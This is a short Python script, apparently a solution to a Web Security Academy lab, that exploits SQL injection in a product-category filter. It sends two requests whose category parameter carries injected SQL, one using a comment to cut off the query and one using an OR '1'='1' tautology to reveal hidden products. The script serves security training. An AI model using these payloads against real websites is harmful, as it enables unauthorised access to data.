"""
Script: sqli-where-clause.py
Description: This script demonstrates how to exploit a SQL injection vulnerability in the WHERE clause of a SQL query.
The script sends two HTTP GET requests to the target web application. The first request retrieves hidden data from the "Accessories" category by injecting a SQL comment to bypass the original query. 
The second request retrieves hidden data across all categories by injecting a tautology that always evaluates to true.
"""

import requests
from bs4 import BeautifulSoup

# this function prints all the product names in the response, product listing style {section name='container-list-tiles' {div {h3, product name}} }
def print_product_names(html_response):
    soup = BeautifulSoup(html_response, 'html.parser')
    product_names = soup.select('.container-list-tiles h3')
    for product in product_names:
        print(product.text.strip())

session = requests.session()
base_url = 'https://0a0e0032049208f58126e359006500b8.web-security-academy.net'

# ? retrieve hidden data from Accessories category
accessories_response = session.get(f"{base_url}/filter?category=Accessories' --")
# print("Products in Accessories category:")
# print_product_names(accessories_response.text)

# ? retrieve hidden data across all categories
all_response = session.get(f"{base_url}/filter?category=Gifts' OR '1'='1' --")
# print("Products in all categories:")
# print_product_names(all_response.text)
